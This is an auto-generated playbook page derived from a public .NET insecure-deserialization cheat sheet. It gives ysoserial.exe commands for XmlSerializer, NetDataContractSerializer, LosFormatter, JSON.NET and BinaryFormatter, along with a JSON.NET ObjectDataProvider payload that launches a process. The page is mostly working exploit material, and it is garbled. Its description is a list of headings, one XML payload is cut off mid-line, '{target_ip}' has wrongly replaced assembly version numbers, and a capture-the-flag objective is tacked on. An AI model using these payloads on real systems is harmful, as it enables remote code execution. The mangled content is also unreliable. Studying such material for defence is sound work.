# NET Deserialization

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7C3DC3064DAABD31`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Insecure Deserialization/DotNET.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Deserialization/DotNET.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Detection Tools Formatters XmlSerializer DataContractSerializer NetDataContractSerializer LosFormatter JSON.NET BinaryFormatter POP Gadgets References

## Concept

Detection Tools Formatters XmlSerializer DataContractSerializer NetDataContractSerializer LosFormatter JSON.NET BinaryFormatter POP Gadgets References

## Objective

Reproduce the documented solution for NET Deserialization and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- XmlSerializer
- NetDataContractSerializer
- LosFormatter
- JSON.NET

## Tools

file

## Phases

### analysis: XmlSerializer

In C# source code, look for XmlSerializer(typeof());. The attacker must control the type of the XmlSerializer. Payload output: XML

Documented artifact:
.\ysoserial.exe -g ObjectDataProvider -f XmlSerializer -c "calc.exe"

    
        
        
            Parse
            
                
                    <![CDATA[<ResourceDictionary xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation" xmlns:d="http://schemas.microsoft.com/winfx/2006/xaml" xmlns:b="clr-namespace:System;assembly=mscorlib" xmlns:c="clr-namespace:System.Diagnostics;assembly=sy

### analysis: NetDataContractSerializer

It extends the System.Runtime.Serialization.XmlObjectSerializer class and is capable of serializing any type annotated with serializable attribute as BinaryFormatter. In C# source code, look for NetDataContractSerializer().ReadObject(). Payload output: XML

```bash
.\ysoserial.exe -f NetDataContractSerializer -g TypeConfuseDelegate -c "calc.exe" -o base64 -t
```

### analysis: LosFormatter

Use BinaryFormatter internally.

```bash
.\ysoserial.exe -f LosFormatter -g TypeConfuseDelegate -c "calc.exe" -o base64 -t
```

### analysis: JSON.NET

In C# source code, look for JsonConvert.DeserializeObject(json, new JsonSerializerSettings. Payload output: JSON

```bash
.\ysoserial.exe -f Json.Net -g ObjectDataProvider -o raw -c "calc.exe" -t
{
    '$type':'System.Windows.Data.ObjectDataProvider, PresentationFramework, Version={target_ip}, Culture=neutral, PublicKeyToken=31bf3856ad364e35',
    'MethodName':'Start',
    'MethodParameters':{
        '$type':'System.Collections.ArrayList, mscorlib, Version={target_ip}, Culture=neutral, PublicKeyToken=b77a5c561934e089',
        '$values':['cmd', '/c calc.exe']
    },
    'ObjectInstance':{'$type':'System.Diagnostics.Process, System, Version={target_ip}, Culture=neutral, PublicKeyToken=b77a5c561934e089'}
}
```

### analysis: BinaryFormatter

The BinaryFormatter type is dangerous and is not recommended for data processing. Applications should stop using BinaryFormatter as soon as possible, even if they believe the data they're processing to be trustworthy. BinaryFormatter is insecure and can’t be made secure. In C# source code, look for System.Runtime.Serialization.Binary.BinaryFormatter. Exploitation requires [Serializable] or ISerializable interface. Payload output: Binary

```bash
./ysoserial.exe -f BinaryFormatter -g PSObject -o base64 -c "calc" -t
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Insecure Deserialization/DotNET.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Deserialization/DotNET.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
